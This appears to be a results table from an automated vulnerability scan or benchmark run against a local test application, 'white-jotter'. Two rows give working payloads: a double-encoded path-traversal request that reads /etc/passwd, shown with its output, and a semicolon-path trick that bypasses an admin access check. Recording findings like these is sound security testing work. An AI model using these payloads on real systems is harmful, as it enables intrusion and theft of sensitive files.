| target | class | endpoint | verdict | proof signal | evidence |
|---|---|---|---|---|---|
| white-jotter | path-traversal | `/api/file/` | **CONFIRMED** | content-canary | GET http://localhost:18443/api/file/%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd -> root:x:0:0:root:/root:/bin/bash |
| white-jotter | sqli | `/api/search?keywords` | **MISSED** | db-readback | — |
| white-jotter | access-control | `/api/admin/user` | **CONFIRMED** | baseline-diff | GET /api/;/admin/user returned privileged data absent from the non-privileged unauth baseline |
